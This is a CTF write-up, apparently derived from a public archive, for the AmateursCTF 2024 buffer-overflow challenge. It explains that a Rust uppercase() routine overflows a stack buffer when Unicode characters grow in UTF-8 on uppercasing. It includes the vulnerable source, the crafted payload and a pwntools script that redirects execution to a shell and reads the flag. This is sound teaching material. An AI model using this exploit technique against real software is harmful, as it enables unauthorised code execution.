# AmateursCTF 2024 — buffer-overflow

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7FB419E58D935A44`
> Repository: r3b0rnsh4d0ws/ctf-archive
> Original path: writeups/AmateursCTF-2024/Pwn/amateursctf_2024_buffer_overflow.md
> Source: https://github.com/r3b0rnsh4d0ws/ctf-archive/blob/554b7511a5aaaa12143fbda0dd6c65a093ca81ad/writeups/AmateursCTF-2024/Pwn/amateursctf_2024_buffer_overflow.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** CTF Archive
**Difficulty:** 

## Description

Rust uppercase() in libchal.so copies the *uppercased* string length (bytes.len()) into a fixed 0x1020-byte stack buffer with no destination-size check. Picking a Unicode char whose uppercase form is *longer in UTF-8* (U+0240 ɀ 2B → U+2C7F Ɀ 3B, +1 byte/char) lets us stretch the output past the saved RIP. The ret address bytes must be invariant under to_uppercase; we craft the tail so it lands on win+1 (0x4012a1), whose mov rbp,rsp repairs the clobbered stack pointer so system("/bin/sh") runs.

## Concept

Rust uppercase() in libchal.so copies the *uppercased* string length (bytes.len()) into a fixed 0x1020-byte stack buffer with no destination-size check. Picking a Unicode char whose uppercase form is *longer in UTF-8* (U+0240 ɀ 2B → U+2C7F Ɀ 3B, +1 byte/char) lets us stretch the output past the saved RIP. The ret address bytes must be invariant under to_uppercase; we craft the tail so it lands on win+1 (0x4012a1), whose mov rbp,rsp repairs the clobbered stack pointer so system("/bin/sh") runs.

## Objective

Reproduce the documented solution for AmateursCTF 2024 — buffer-overflow and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Source (chal.rs)
- Crafting the return address
- Exploit

## Tools

python, pwntools, checksec

## Phases

### exploitation: Source (chal.rs)

Perform the documented Source (chal.rs) step.

```rust
#[no_mangle]
pub extern "C" fn uppercase(src: *const u8, srclen: usize, dst: *mut u8) {
    unsafe {
        let upper = ManuallyDrop::new(
            str::from_utf8(slice::from_raw_parts(src, srclen)).unwrap().to_uppercase());
        let bytes = upper.as_bytes();
        let bytes_ptr = bytes.as_ptr();
        ptr::copy_nonoverlapping(bytes_ptr, dst, bytes.len());  // <-- overflow
    }
}
```

### analysis: Crafting the return address

Only bytes *invariant* under to_uppercase can pass through (digits, @, control bytes like \x12, multi-byte chars like ¡, NULs — all valid UTF-8). Payload: '\xc2\xa1' = U+00A1 ¡, invariant (2B), \x12 (1B), '@' (1B), \x00×5 Output offset 0x1028..0x1030 = A1 12 40 00 00 00 00 00 = 0x4012A1 = win+1

**Expected:** '\xc9\x80'*0x562  +  'a'  +  '\xc2\xa1\x12\x40\x00\x00\x00\x00\x00'

### exploitation: Exploit

Perform the documented Exploit step.

```python
from pwn import *
import time
exe = ELF('./chal')
ld, libdir = './lib/ld-linux-x86-64.so.2', './lib'
io = process([ld, '--library-path', libdir, exe.path])
payload = b'\xc9\x80' * 0x562 + b'a' + b'\xc2\xa1\x12\x40\x00\x00\x00\x00\x00'
io.sendline(payload)              # overflow -> land at win+1
time.sleep(0.5)                   # let read() finish so shell cmds stay in pipe
io.sendline(b'cat flag.txt; exit')
print(io.recvall(timeout=3))
```

## Source

- Repository: `r3b0rnsh4d0ws/ctf-archive`
- Path: `writeups/AmateursCTF-2024/Pwn/amateursctf_2024_buffer_overflow.md`
- Commit: `554b7511a5aaaa12143fbda0dd6c65a093ca81ad`
- URL: https://github.com/r3b0rnsh4d0ws/ctf-archive/blob/554b7511a5aaaa12143fbda0dd6c65a093ca81ad/writeups/AmateursCTF-2024/Pwn/amateursctf_2024_buffer_overflow.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
